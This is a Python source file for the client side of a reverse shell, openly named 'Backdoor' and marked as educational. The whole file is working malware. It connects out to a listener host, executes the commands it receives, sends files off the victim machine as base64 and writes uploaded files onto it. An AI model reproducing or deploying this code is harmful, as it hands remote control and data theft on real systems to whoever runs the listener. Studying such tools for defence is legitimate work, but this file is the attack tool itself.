#!/usr/bin/env python3
"""
Reverse Shell Agent (Victim / Client side).

⚠️ FOR EDUCATIONAL PURPOSES ONLY — run only on systems you own
or have explicit written permission to test.
"""
from __future__ import annotations

import base64
import json
import logging
import os
import socket
import struct
import subprocess
import sys
from typing import Any

# Allow importing config.py from the project root
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))
import config  # noqa: E402

logging.basicConfig(
    level=getattr(logging, config.LOG_LEVEL, logging.INFO),
    format="[%(asctime)s] [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("backdoor")


class Backdoor:
    """Reverse shell agent with length-prefixed JSON framing."""

    def __init__(self, host: str, port: int) -> None:
        self.host = host
        self.port = port
        self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    # ------------------------------------------------------------------ #
    # Networking                                                         #
    # ------------------------------------------------------------------ #
    def connect(self) -> None:
        self.connection.connect((self.host, self.port))
        log.info("Connected to %s:%d", self.host, self.port)

    def _recv_exact(self, n: int) -> bytes:
        buf = b""
        while len(buf) < n:
            chunk = self.connection.recv(n - len(buf))
            if not chunk:
                raise ConnectionError("Listener closed the connection")
            buf += chunk
        return buf

    def safe_send(self, data: Any) -> None:
        payload = json.dumps(data).encode(config.ENCODING)
        if len(payload) > config.MAX_PAYLOAD_SIZE:
            raise ValueError("Payload too large")
        header = struct.pack(">I", len(payload))
        self.connection.sendall(header + payload)

    def safe_receive(self) -> Any:
        header = self._recv_exact(4)
        (length,) = struct.unpack(">I", header)
        if length > config.MAX_PAYLOAD_SIZE:
            raise ValueError("Incoming payload too large")
        payload = self._recv_exact(length)
        return json.loads(payload.decode(config.ENCODING))

    # ------------------------------------------------------------------ #
    # Commands                                                           #
    # ------------------------------------------------------------------ #
    @staticmethod
    def change_path(path: str) -> str:
        os.chdir(path)
        return f"[+] cwd -> {os.getcwd()}"

    @staticmethod
    def read_file(path: str) -> str:
        with open(path, "rb") as f:
            return base64.b64encode(f.read()).decode(config.ENCODING)

    @staticmethod
    def write_file(path: str, b64_content: str) -> str:
        with open(path, "wb") as f:
            f.write(base64.b64decode(b64_content))
        return f"[+] Uploaded to {path}"

    @staticmethod
    def run_system_command(command: list[str]) -> str:
        try:
            output = subprocess.check_output(
                command, shell=(os.name == "nt"), stderr=subprocess.STDOUT
            )
            return output.decode(config.ENCODING, errors="replace")
        except subprocess.CalledProcessError as exc:
            return exc.output.decode(config.ENCODING, errors="replace")

    # ------------------------------------------------------------------ #
    # Main loop                                                          #
    # ------------------------------------------------------------------ #
    def run(self) -> None:
        try:
            while True:
                command = self.safe_receive()
                if not isinstance(command, list) or not command:
                    self.safe_send("[-] Invalid command")
                    continue

                verb = command[0].lower()

                try:
                    if verb == "exit":
                        break
                    elif verb == "cd" and len(command) > 1:
                        result = self.change_path(command[1])
                    elif verb == "download" and len(command) > 1:
                        result = self.read_file(command[1])
                    elif verb == "upload" and len(command) > 2:
                        result = self.write_file(command[1], command[2])
                    else:
                        result = self.run_system_command(command)
                except Exception as exc:  # noqa: BLE001
                    result = f"[-] Error: {exc}"

                self.safe_send(result)

        except (ConnectionError, KeyboardInterrupt) as exc:
            log.info("Session ended: %s", exc)
        finally:
            try:
                self.connection.close()
            except OSError:
                pass


def main() -> None:
    agent = Backdoor(config.HOST, config.PORT)
    agent.connect()
    agent.run()


if __name__ == "__main__":
    main()
